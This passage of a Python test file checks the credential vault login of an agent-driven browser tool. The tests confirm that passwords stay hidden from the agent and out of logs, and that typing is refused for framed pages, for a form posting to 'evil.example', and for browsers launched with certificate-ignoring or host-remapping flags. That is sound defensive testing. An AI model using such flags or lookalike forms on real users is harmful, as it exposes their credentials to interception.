    assert not login_seal.any_sealing(), sealed_state()


async def test_enter_goes_to_the_checked_field_when_a_script_moved_the_focus(
    site, tmp_path
):
    """T-24770 (review of 434475f1): Enter goes to whatever has focus. A script that
    moves it to a button of another form after the last typed character used to get the
    key; the checked field is focused again right before Enter, so the form the check
    read is the one submitted and the other form's button is never pressed."""
    unlocked_vault({"work": _entry(site, "/focus-stolen")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
        assert result["outcome"] == "logged_in", (result, site.posts)
    assert [p["path"] for p in site.posts] == ["/login"]


async def test_a_login_form_framed_by_another_page_is_not_typed_into(
    site, tmp_path, monkeypatch
):
    """The field's own frame is on a login host, but the page around it is not:
    the top frame is checked too. The framing page here is the SAME host the test
    site serves from, so the top URL is made to read as another origin."""
    unlocked_vault({"work": _entry(site, "/framed-login")})
    real = login_flow._frame_url

    def framed_by_a_stranger(tree, frame_id):
        url = real(tree, frame_id)
        return "https://framer.example/" if frame_id is None else url

    monkeypatch.setattr(login_flow, "_frame_url", framed_by_a_stranger)
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        assert "not on a host" in str(caught.value)
    assert site.posts == []


async def test_an_unknown_form_needs_the_user(site, tmp_path):
    unlocked_vault({"work": _entry(site, "/unknown")})
    async with _browser(tmp_path) as iid:
        login_flow.FIELD_WAIT_S = login_flow.RELOAD_WAIT_S = 2.0
        try:
            result = await _run(iid)
        finally:
            login_flow.FIELD_WAIT_S = 15.0
            login_flow.RELOAD_WAIT_S = 8.0
        assert result["outcome"] == "needs_user", result
    assert site.posts == []


async def test_a_login_page_on_another_host_gets_nothing_typed(site, tmp_path):
    unlocked_vault({"work": _entry(site, "/to-other-host")})
    async with _browser(tmp_path) as iid:
        before = await _tab_ids(iid)
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        assert "not on a host" in str(caught.value)
        assert RIGHT not in str(caught.value)
        assert set(await _tab_ids(iid)) <= set(before)
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_the_seal_and_the_tab_are_dropped_when_the_flow_raises(
    site, tmp_path, monkeypatch
):
    unlocked_vault({"work": _entry(site)})

    async def boom(tab, kind):
        raise RuntimeError("the page went wrong")

    monkeypatch.setattr(login_form, "find_field", boom)
    async with _browser(tmp_path) as iid:
        before = await _tab_ids(iid)
        with pytest.raises(RuntimeError):
            await _run(iid)
        assert not login_seal.sealing(iid)
        assert set(await _tab_ids(iid)) <= set(before)
    assert audit_outcomes()[-1] == "error"


def audit_outcomes():
    return [
        json.loads(line)["outcome"]
        for line in vault_store.AUDIT_PATH.read_text(encoding="utf-8").splitlines()
    ]


async def test_the_seal_refuses_the_agent_while_the_login_runs(
    site, tmp_path, monkeypatch
):
    """Mid-login, the sealed tab is not in ``list_tabs`` and a tool naming it is
    refused; the login itself is not disturbed."""
    unlocked_vault({"work": _entry(site)})
    seen = {}
    real = login_form.find_field

    async def spying(tab, kind):
        tab_id = str(tab.target.target_id)
        seen["listed"] = tab_id in [
            t["tab_id"] for t in await get_fn("list_tabs")(instance_id=seen["iid"])
        ]
        try:
            await get_fn("get_page_content")(instance_id=seen["iid"], tab_id=tab_id)
        except ToolError as error:
            seen["refused"] = str(error)
        return await real(tab, kind)

    monkeypatch.setattr(login_form, "find_field", spying)
    async with _browser(tmp_path) as iid:
        seen["iid"] = iid
        assert (await _run(iid))["outcome"] == "logged_in"
    assert seen["listed"] is False
    assert seen["refused"] == login_seal.REFUSAL


async def test_a_provider_entry_signs_the_provider_account_in(site, tmp_path):
    unlocked_vault({"work": _entry(site), "shop": provider_entry(via="work")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid, "shop")
        assert result["outcome"] == "use_provider", result
        assert result["label"] == "shop"
        assert await _is_home(iid, site)


async def test_every_attempt_is_audited_without_a_secret(site, tmp_path):
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        await _run(iid)
    text = vault_store.AUDIT_PATH.read_text(encoding="utf-8")
    assert audit_outcomes() == ["logged_in"]
    assert RIGHT not in text
    assert USER not in text


@pytest.mark.parametrize(
    "argument",
    [
        "-ignore-certificate-errors",
        "/ignore-certificate-errors",
        "--Ignore-Certificate-Errors",
        "-host-resolver-rules=MAP accounts.example.com 127.0.0.1:1",
    ],
)
async def test_a_browser_started_with_another_spelling_of_a_forbidden_flag_is_refused(
    site, tmp_path, argument
):
    """Chrome reads ``-flag``, ``/flag`` and any case as the flag (the review's repro)."""
    unlocked_vault({"work": _entry(site)})
    spawn, close = get_fn("spawn_browser"), get_fn("close_instance")
    with spawn_before_the_vault():
        spawned = await spawn(
            headless=True,
            user_data_dir=str(tmp_path / "spelling"),
            browser_args=[argument],
            **sandbox_kwargs(),
        )
    iid = spawned["instance_id"]
    try:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
        assert "vault logins are refused" in str(caught.value)
        assert RIGHT not in str(caught.value)
    finally:
        await close(instance_id=iid)
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_cancelled_login_never_has_its_tab_open_while_the_seal_is_down(
    site, tmp_path, monkeypatch
):
    """The review's repro: anyio scopes are level-triggered, so a cancelled login's
    next ``await`` raises again. Cancelled twice, the seal must still outlive the
    tab: at no moment is the sealed tab listed or scriptable."""
    unlocked_vault({"work": _entry(site)})
    parked_in = asyncio.get_running_loop().create_future()

    async def parked(tab, entry):
        # The login is now INSIDE its work: its tab is open, sealed and armed. This
        # is the signal the cancel waits for. A sleep after the seal first appears
        # (the test's old way) is not: the tab is sealed BEFORE the login arms it
        # (``_open_sealed_tab``: focus emulation, service-worker bypass), which
        # takes about 0.3-0.5 s, and a cancel that lands inside that window is a
        # different path (the open's own cleanup, which holds a tab Chrome is slow
        # to close sealed for good) that this test does not claim to test (T-25003).
        parked_in.set_result(str(tab.target.target_id))
        await asyncio.sleep(60)

    monkeypatch.setattr(login_flow, "_sealed_login", parked)
    async with _browser(tmp_path) as iid:
        task = asyncio.create_task(_run(iid))
        async with asyncio.timeout(STEP_BOUND_S):
            sealed = await parked_in
        assert login_seal.is_sealed(iid, sealed)
        task.cancel()
        await asyncio.sleep(0)
        task.cancel()
        exposed = []
        # Bounded by time, not by a count of polls: how long the cleanup takes
        # (a cancelled login's strays are closed by a task of their own) depends
        # on the machine, and the invariant is about ORDER, not speed.
        end = asyncio.get_running_loop().time() + 60
        while asyncio.get_running_loop().time() < end:
            listed = sealed in await _tab_ids(iid)
            try:
                await get_fn("execute_script")(
                    instance_id=iid, tab_id=sealed, script="location.href"
                )
                reached = True
            except ToolError:
                reached = False
            if listed or reached:
                exposed.append((listed, reached, login_seal.sealing(iid)))
            if task.done() and not login_seal.sealing(iid):
                break
            await asyncio.sleep(0.01)
        with pytest.raises(asyncio.CancelledError):
            await task
        # the tab a cancelled login left is closed by a task of its own
        await asyncio.gather(*tuple(login_flow._STRAYS))
        assert exposed == []
        assert not login_seal.sealing(iid)
        assert not login_seal.is_sealed(iid, sealed)
        # the tab really is gone, not merely unlisted
        browser = await runtime.browser_manager.get_browser(iid)
        await tab_open.update_targets(browser)
        assert tab_open.find(browser, sealed) is None


async def test_a_cancel_after_chrome_makes_the_login_tab_leaves_no_blank_tab(
    site, tmp_path, monkeypatch
):
    """A cancel that lands after Chrome created the login's tab and before the open
    returned: the tab is not yet sealed by id, so it must be closed, not left as a
    visible blank tab."""
    unlocked_vault({"work": _entry(site)})
    real_open = tab_open.open_tab

    async def open_then_cancelled(*args, **kwargs):
        await real_open(*args, **kwargs)
        raise asyncio.CancelledError

    async with _browser(tmp_path) as iid:
        # the spawn's own background work opens tabs through the same function
        browser = await runtime.browser_manager.get_browser(iid)
        await login_persistence.settle_session_restore(browser)
        monkeypatch.setattr(tab_open, "open_tab", open_then_cancelled)
        await tab_open.update_targets(browser)
        # F7: every target there is NOW, the spawn's own internal ones included.
        # A tab that goes away on its own (the session-restore tab) must not make
        # this test fail; only a tab that is NEW and stays is the defect.
        known = {str(t.target.target_id) for t in browser.tabs}
        with pytest.raises(asyncio.CancelledError):
            await _run(iid)
        await asyncio.gather(*getattr(login_flow, "_STRAYS", ()))
        await asyncio.sleep(1)
        assert not login_seal.sealing(iid)
        await tab_open.update_targets(browser)
        now = {str(t.target.target_id) for t in browser.tabs}
        assert now - known == set(), "the login's tab was left behind"
        assert not set(await _tab_ids(iid)) - known


async def test_a_tab_kept_after_a_cancelled_arming_is_released_when_chrome_closes_it(
    site, tmp_path, monkeypatch
):
    """T-25399: a login cancelled while its tab is being armed, whose stray tab Chrome
    will not close, keeps that tab sealed (``login_seal.keep``). Nothing removed it, so
    the seal outlived the tab for the life of the backend. It must stay while the tab
    is open (hidden, refused) and go the moment Chrome says the tab is destroyed."""
    unlocked_vault({"work": _entry(site)})
    real_open, real_send = tab_open.open_tab, tab_open.send
    refusing = True

    async def open_then_cancelled(*args, **kwargs):
        await real_open(*args, **kwargs)
        raise asyncio.CancelledError

    async def send(browser, command, *args):
        if refusing and getattr(command, "__name__", "") == "close_target":
            raise RuntimeError("Chrome refused")
        return await real_send(browser, command, *args)

    async with _browser(tmp_path) as iid:
        browser = await runtime.browser_manager.get_browser(iid)
        await login_persistence.settle_session_restore(browser)
        await tab_open.update_targets(browser)
        known = {str(t.target.target_id) for t in browser.tabs}
        monkeypatch.setattr(tab_open, "open_tab", open_then_cancelled)
        monkeypatch.setattr(tab_open, "send", send)
        monkeypatch.setattr(login_flow, "_CLOSE_RETRY_S", 0.01)
        with pytest.raises(asyncio.CancelledError):
            await _run(iid)
        await asyncio.gather(*login_flow._STRAYS)
        (kept,) = login_seal._unclosed.get(iid, set()) - known
        # Open in Chrome, so sealed: hidden from the tools and refused by id.
        await tab_open.update_targets(browser)
        assert tab_open.find(browser, kept) is not None
        assert login_seal.is_sealed(iid, kept)
        assert kept not in await _tab_ids(iid)
        with pytest.raises(ToolError):
            await get_fn("execute_script")(
                instance_id=iid, tab_id=kept, script="location.href"
            )
        # Chrome closes it late: the seal goes with it, and only then.
        refusing = False
        await tab_open.send(browser, cdp.target.close_target, cdp.target.TargetID(kept))
        end = asyncio.get_running_loop().time() + 30
        while login_seal.is_sealed(iid, kept):
            assert asyncio.get_running_loop().time() < end, "the seal outlived the tab"
            await asyncio.sleep(0.05)
        assert kept not in login_seal._unclosed.get(iid, set())
        await tab_open.update_targets(browser)
        assert tab_open.find(browser, kept) is None


async def test_a_login_the_browser_stops_answering_is_a_bounded_refusal(
    site, tmp_path, monkeypatch
):
    """The macOS publish gate hung for 300 s inside a login and said nothing (no
    CDP call has a bound of its own). A login that never ends is now stopped, with
    a message that says only what is known, its tab closed and its seal down, and
    audited as ``timed_out``, not ``refused``: the submit may have gone through. It
    is NOT a rejection, so the entry is not frozen. The OUTER bound here is only so
    a tree without the budget fails in 20 s instead of hanging."""
    unlocked_vault({"work": _entry(site)})

    async def never(tab, entry):
        await asyncio.Event().wait()

    monkeypatch.setattr(login_flow, "_sealed_login", never)
    monkeypatch.setattr(login_flow, "LOGIN_BUDGET_S", 1.5)
    async with _browser(tmp_path) as iid:
        before = await _tab_ids(iid)
        async with asyncio.timeout(20):
            with pytest.raises(
                login_flow.LoginTimedOutError, match=r"did not finish within 1\.5 s"
            ) as caught:
                await _run(iid)
        said = str(caught.value)
        assert "whether the form was already submitted is not known" in said
        assert said.split("; next: ", maxsplit=1)[0].endswith("; its tab is closed")
        assert "cleared" not in said
        assert not login_seal.sealing(iid)
        assert set(await _tab_ids(iid)) <= set(before)
    assert audit_outcomes()[-1] == "timed_out"
    assert not vault_store.entry("work").get("frozen")


async def test_a_timed_out_login_whose_tab_will_not_close_says_so(
    site, tmp_path, monkeypatch
):
    """The tab's fate is read AFTER the cleanup: the message must not say "closed"
    for a tab that is not, and carries the same note a finished login does."""
    unlocked_vault({"work": _entry(site)})
    real_send = tab_open.send

    async def refusing_close(instance_id, tab_id):
        return False

    async def send(browser, command, *args):
        if getattr(command, "__name__", "") == "close_target":
            raise RuntimeError("Chrome refused")
        return await real_send(browser, command, *args)

    reached = asyncio.Event()

    async def never(tab, entry):
        reached.set()
        await asyncio.Event().wait()

    monkeypatch.setattr(runtime.browser_manager, "close_tab", refusing_close)
    monkeypatch.setattr(tab_open, "send", send)
    monkeypatch.setattr(login_flow, "_CLOSE_RETRY_S", 0.01)
    monkeypatch.setattr(login_flow, "_sealed_login", never)
    # The budget must outlast the OPEN of the login's tab, which takes seconds on a
    # loaded machine: a budget that ended first left no tab to refuse to close (the
    # message then said "closed"), which is a different test.
    monkeypatch.setattr(login_flow, "LOGIN_BUDGET_S", 15.0)
    async with _browser(tmp_path) as iid:
        async with asyncio.timeout(60):
            with pytest.raises(login_flow.LoginTimedOutError) as caught:
                await _run(iid)
        said = str(caught.value)
        assert reached.is_set(), f"the budget ended before the tab was open: {said}"
        assert said.split("; next: ", maxsplit=1)[0].endswith(login_flow.UNCLOSED_NOTE)
        assert "its tab is closed" not in said
        assert len(login_seal._unclosed.get(iid, ())) == 1
    assert audit_outcomes()[-1] == "timed_out"


async def _unreachable(iid, tab_id):
    """The sealed tab is not listed and no tool that names it runs."""
    assert tab_id not in await _tab_ids(iid)
    for call, extra in (
        ("execute_script", {"script": "location.href"}),
        ("take_screenshot", {}),
    ):
        with pytest.raises(ToolError):
            await get_fn(call)(instance_id=iid, tab_id=tab_id, **extra)


async def test_a_budget_that_fires_after_the_password_is_typed_leaves_nothing_behind(
    site, tmp_path, monkeypatch
):
    """The budget lands with the secret IN the field. Until the cleanup ends the
    seal holds and no tool can address the tab; the cleanup clears the field and
    closes the tab; the attempt is ``timed_out`` and nothing was submitted."""
    unlocked_vault({"work": _entry(site)})
    real_type, real_clear = login_flow._type_into, login_form.clear_passwords
    real_cleanup = login_flow._cleanup
    gate, typed, seen = asyncio.Event(), asyncio.Event(), {}
    read = "document.querySelector('input[type=password]').value"

    async def type_then_stall(tab, kind, text, hosts):
        held = await real_type(tab, kind, text, hosts)
        if kind == "password":
            seen["typed"] = await tab.evaluate(read) == RIGHT
            typed.set()
            await asyncio.Event().wait()
        return held

    async def spying_clear(tab):
        await real_clear(tab)
        seen["after_clear"] = await tab.evaluate(read)

    async def stalled(*args):
        await gate.wait()
        return await real_cleanup(*args)

    monkeypatch.setattr(login_flow, "_type_into", type_then_stall)
    monkeypatch.setattr(login_form, "clear_passwords", spying_clear)
    monkeypatch.setattr(login_flow, "_cleanup", stalled)
    monkeypatch.setattr(login_flow, "LOGIN_BUDGET_S", 12.0)
    monkeypatch.setattr(login_flow, "CLEANUP_BUDGET_S", 0.5)
    async with _browser(tmp_path) as iid:
        task = asyncio.create_task(_run(iid))
        async with asyncio.timeout(30):
            await typed.wait()
        tab_id = next(iter(login_seal._tabs[iid]))
        assert seen["typed"] is True, "the secret was not in the field when it stalled"
        await _unreachable(iid, tab_id)
        async with asyncio.timeout(40):
            with pytest.raises(login_flow.LoginTimedOutError) as caught:
                await task
        # a CI log of a stalled login says WHERE it stalled (never a secret)
        assert "(it was reading back the password)" in str(caught.value)
        assert RIGHT not in str(caught.value)
        # the caller has its answer; the cleanup has not run, so the seal must hold
        assert login_seal.sealing(iid)
        assert "after_clear" not in seen
        await _unreachable(iid, tab_id)
        gate.set()
        async with asyncio.timeout(30):
            await asyncio.gather(*login_flow._CLEANUPS)
        assert seen["after_clear"] == ""
        assert not login_seal.sealing(iid)
        browser = await runtime.browser_manager.get_browser(iid)
        await tab_open.update_targets(browser)
        assert tab_open.find(browser, tab_id) is None
    assert audit_outcomes()[-1] == "timed_out"
    assert not vault_store.entry("work").get("frozen")
    assert site.posts == []


async def test_a_cleanup_whose_steps_never_answer_ends_with_the_tab_sealed(
    site, tmp_path, monkeypatch
):
    """Bounded without unsealing: a clear or a close that never returns ends as a
    tab NOT known closed, which stays sealed for good (the cost of a browser that
    stopped answering is a hidden tab, never an exposed one)."""
    unlocked_vault({"work": _entry(site)})

    async def done(tab, entry):
        return "logged_in", "signed in"

    async def hangs(*args, **kwargs):
        await asyncio.Event().wait()

    monkeypatch.setattr(login_flow, "_sealed_login", done)
    monkeypatch.setattr(login_form, "clear_passwords", hangs)
    monkeypatch.setattr(login_flow, "_close_tab", hangs)
    monkeypatch.setattr(login_flow, "CLEAR_BUDGET_S", 0.3)
    monkeypatch.setattr(login_flow, "CLOSE_BUDGET_S", 0.3)
    async with _browser(tmp_path) as iid:
        async with asyncio.timeout(20):
            result = await _run(iid)
        assert result["detail"] == "signed in" + login_flow.UNCLOSED_NOTE
        assert not login_seal.sealing(iid)
        (leftover,) = login_seal._unclosed[iid]
        assert login_seal.is_sealed(iid, leftover)
        await _unreachable(iid, leftover)


async def test_a_cleanup_that_hangs_is_not_waited_for_and_the_tab_stays_sealed(
    site, tmp_path, monkeypatch
):
    unlocked_vault({"work": _entry(site)})
    real_cleanup, gate = login_flow._cleanup, asyncio.Event()

    async def done(tab, entry):
        return "logged_in", "signed in"

    async def stalled(*args):
        await gate.wait()
        return await real_cleanup(*args)

    monkeypatch.setattr(login_flow, "_sealed_login", done)
    monkeypatch.setattr(login_flow, "_cleanup", stalled)
    monkeypatch.setattr(login_flow, "CLEANUP_BUDGET_S", 0.5)
    async with _browser(tmp_path) as iid:
        async with asyncio.timeout(20):
            result = await _run(iid)
        assert result["detail"] == "signed in" + login_flow.UNCLOSED_NOTE
        assert login_seal.sealing(iid), "the seal must outlive a cleanup still running"
        gate.set()
        async with asyncio.timeout(20):
            await asyncio.gather(*login_flow._CLEANUPS)
        assert not login_seal.sealing(iid)


async def test_a_tab_that_will_not_close_stays_sealed_and_is_reported(
    site, tmp_path, monkeypatch
):
    unlocked_vault({"work": _entry(site)})
    manager = runtime.browser_manager
    real_send = tab_open.send

    async def refusing_close(instance_id, tab_id):
        return False

    async def send(browser, command, *args):
        if getattr(command, "__name__", "") == "close_target":
            raise RuntimeError("Chrome refused")
        return await real_send(browser, command, *args)

    monkeypatch.setattr(manager, "close_tab", refusing_close)
    monkeypatch.setattr(tab_open, "send", send)
    monkeypatch.setattr(login_flow, "_CLOSE_RETRY_S", 0.01)
    async with _browser(tmp_path) as iid:
        before = await _tab_ids(iid)
        result = await _run(iid)
        assert result["outcome"] == "logged_in", result
        assert result["detail"].endswith(login_flow.UNCLOSED_NOTE)
        assert not login_seal.sealing(iid)
        leftover = list(login_seal._unclosed.get(iid, ()))
        assert len(leftover) == 1
        # still open in Chrome, but hidden from and refused to every tool
        assert set(await _tab_ids(iid)) <= set(before)
        assert leftover[0] not in await _tab_ids(iid)
        with pytest.raises(ToolError):
            await get_fn("execute_script")(
                instance_id=iid, tab_id=leftover[0], script="location.href"
            )
        with pytest.raises(ToolError):
            await get_fn("take_screenshot")(instance_id=iid, tab_id=leftover[0])


# ------------------------------------------------------------------- the trace


def _flat(trace):
    return json.dumps(trace)


def _saw(trace, key):
    return [step["saw"][key] for step in trace if key in step.get("saw", {})]


async def test_a_login_returns_a_trace_of_what_it_did_and_saw(site, tmp_path):
    token = "Zk3j9fQ2xLp8aB7cD1eRt5"
    unlocked_vault({"work": _entry(site, f"/login?next={RIGHT}&t={token}#frag")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert result["outcome"] == "logged_in", result
    trace = result["trace"]
    did = [step["did"] for step in trace]
    for phrase in ("typing the username", "typing the password", "finished"):
        assert phrase in did, did
    assert [step["n"] for step in trace] == list(range(1, len(trace) + 1))
    assert trace[-1]["saw"] == {"outcome": "logged_in"}
    # where it was: scheme, host and path, never a query or a fragment
    pages = {step["page"] for step in trace if "page" in step}
    # (the sign-in check loads the site's root too, and says so in the trace)
    assert pages <= {site.url("/login"), site.url("/home"), site.url("/")}, pages
    # what it saw: the kinds of field and the frame, with its host and the gate
    assert ["username", "password"] in _saw(trace, "form")
    frames = _saw(trace, "frames")[0]
    assert frames[0]["frame"] == "page"
    assert frames[0]["host"] == "127.0.0.1"
    assert frames[0]["allowed"] is True
    assert frames[0]["usable"] == {"username": 1, "password": 1}
    assert "typing allowed" in _saw(trace, "gate")
    # and no secret, no query, no value
    flat = _flat(trace)
    for hidden in (RIGHT, USER, token, "frag", "?next", "sid="):
        assert hidden not in flat, hidden
    # the same trace is in the audit line
    audit = json.loads(vault_store.AUDIT_PATH.read_text().splitlines()[-1])
    assert audit["trace"] == trace
    assert RIGHT not in vault_store.AUDIT_PATH.read_text()


async def test_no_step_time_of_a_real_login_depends_on_the_length_of_its_secrets(
    site, tmp_path
):
    """T-25002: the typing takes about 46 ms a character, and the time between the
    "typing the password" step and the next one was the password's length. In a real
    Chrome, on a page that rejects both (fake secrets of 6 and 40 characters), the
    typing step and the one after it carry the same time (or one ms apart), in the
    result and in the audit line."""
    short, long = "u" * 6, "u" * 40
    unlocked_vault(
        {
            "short": _entry(site, username=short, password="p" * 6),
            "long": _entry(site, username=long, password="p" * 40),
        }
    )
    async with _browser(tmp_path) as iid:
        results = [await _run(iid, label) for label in ("short", "long")]
    audited = [
        json.loads(line)["trace"]
        for line in vault_store.AUDIT_PATH.read_text().splitlines()
    ]
    for trace in [*(r["trace"] for r in results), *audited]:
        for kind in ("username", "password"):
            [typing] = [s for s in trace if s["did"] == f"typing the {kind}"]
            after = trace[typing["n"]]
            assert after["did"] == f"reading back the {kind}", after
            # the same ms, or one apart (int() of a few unhidden microseconds)
            assert 0 <= after["ms"] - typing["ms"] <= 1, (kind, typing, after)


async def test_the_username_is_in_the_trace_only_for_a_show_username_login(
    site, tmp_path
):
    unlocked_vault({"work": _entry(site, show_username=True)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert result["outcome"] == "logged_in", result
    assert _saw(result["trace"], "username") == [USER]
    assert _flat(result["trace"]).count(USER) == 1
    assert RIGHT not in _flat(result["trace"])


async def test_a_rejection_explains_itself_and_a_page_that_echoes_is_redacted(
    site, tmp_path
):
    """The fuzz: the (wrong) password is in the login URL's query, the username and
    the password are both repeated in the page's own error text, and a token-shaped
    value is in the query. None of them is in the trace, the result or the audit."""
    token = "Zk3j9fQ2xLp8aB7cD1eRt5"
    page = f"/echo-login?next={WRONG}&t={token}"
    unlocked_vault({"work": _entry(site, page, password=WRONG)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert result["outcome"] == "rejected", result
    trace = result["trace"]
    assert _saw(trace, "error")[-1] == "Invalid credentials for [redacted]: [redacted]"
    flat = _flat(trace) + str(result) + vault_store.AUDIT_PATH.read_text()
    for hidden in (WRONG, USER, token, "?next"):
        assert hidden not in flat, hidden
    assert _saw(trace, "form")[-1] == ["username", "password"]
    assert trace[-1]["saw"] == {"outcome": "rejected"}
    assert result["cause"] == "password_rejected"
    assert result["next"] == "`stealthy login edit work`"
    audit = json.loads(vault_store.AUDIT_PATH.read_text().splitlines()[-1])
    assert (audit["cause"], audit["next"]) == (result["cause"], result["next"])
    assert audit["detail"] == result["detail"] or audit["detail"] in result["detail"]


async def test_a_page_with_no_form_says_what_it_held_and_what_to_run(site, tmp_path):
    unlocked_vault({"work": _entry(site, "/unknown")})
    async with _browser(tmp_path) as iid:
        login_flow.FIELD_WAIT_S = login_flow.RELOAD_WAIT_S = 2.0
        try:
            result = await _run(iid)
        finally:
            login_flow.FIELD_WAIT_S = 15.0
            login_flow.RELOAD_WAIT_S = 8.0
    assert result["outcome"] == "needs_user", result
    detail = result["detail"]
    assert "(looked at: the page at http://127.0.0.1:" in detail
    # per document: the path, how long after it loaded and after how many readings
    assert re.search(
        r"/unknown \(read \d+\.\d s after it loaded, reading \d+\): 0 input", detail
    )
    assert "?" not in detail.split("(looked at:")[1]
    assert result["cause"] == "no_form"
    assert result["detail"].endswith(
        "; next: `stealthy login edit work --login-url https://...`"
    )
    assert _saw(result["trace"], "frames")[-1][0]["inputs"] == 0


async def test_a_refusal_names_the_check_the_host_and_the_next_command(site, tmp_path):
    unlocked_vault({"work": _entry(site, "/wrong-action")})
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
    message = str(caught.value)
    assert "the form's action is on evil.example" in message
    assert "stealthy login edit work --host 127.0.0.1 --host evil.example" in message
    assert " [trace: " in message
    assert "not typed: the form's action is on evil.example" in message
    assert RIGHT not in message
    assert USER not in message
    assert site.posts == []
    audit = json.loads(vault_store.AUDIT_PATH.read_text().splitlines()[-1])
    assert audit["outcome"] == "refused"
    assert audit["trace"][-1]["saw"] == {"outcome": "refused"}


async def test_an_unknown_label_says_how_to_list_the_stored_ones(site, tmp_path):
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid, label="nope")
    assert "`stealthy login list`" in str(caught.value)


async def test_a_first_visit_that_only_sets_a_cookie_is_loaded_again(site, tmp_path):
    """A clean profile's first load of some sign-in pages (Newegg's SSO, measured)
    is an error page that sets the cookie the page needs; the second load shows the
    form. Without the second load the login ended 'no form found' on a new user."""
    unlocked_vault({"work": _entry(site, "/cold-login")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert result["outcome"] == "logged_in", result
    did = [step["did"] for step in result["trace"]]
    assert did.count("loading the login page again") == 1, did


async def test_a_first_page_that_settled_empty_is_loaded_again_without_waiting_it_out(
    site, tmp_path, monkeypatch
):
    """The cold-start error page holds no form and no frame. It is loaded again once it
    has settled (3 s), not after the whole form wait (15 s, measured on a new user's
    real sign-in), and the trace says why."""
    monkeypatch.setattr(login_flow, "FIELD_WAIT_S", 15.0)
    monkeypatch.setattr(login_flow, "RELOAD_WAIT_S", 8.0)
    unlocked_vault({"work": _entry(site, "/cold-login")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert result["outcome"] == "logged_in", result
    steps = {step["did"]: step for step in result["trace"]}
    again = steps["loading the login page again"]
    waited_ms = again["ms"] - steps["waiting for the login form"]["ms"]
    assert waited_ms < 8000, waited_ms
    assert "settled with no form and no frame" in again["saw"]["reload"]


async def test_a_redirect_and_a_cookie_that_leave_the_site_still_offering_sign_in_is_not_logged_in(
    site, tmp_path
):
    """The false positive found on a real site: the sign-in URL sends the browser on
    and a cookie is set, for reasons other than a session, and the page it lands on
    still offers "Sign in". ``needs_user``, never ``logged_in``."""
    unlocked_vault({"work": _entry(site, "/sso-login")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert result["outcome"] == "needs_user", result
    assert result["cause"] == "not_confirmed", result
    assert "still offers to sign in" in result["detail"], result


async def test_a_real_sign_in_is_confirmed_on_the_sites_home_page(site, tmp_path):
    unlocked_vault({"work": _entry(site)})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert result["outcome"] == "logged_in", result
    assert "home page offers no sign-in" in result["detail"], result
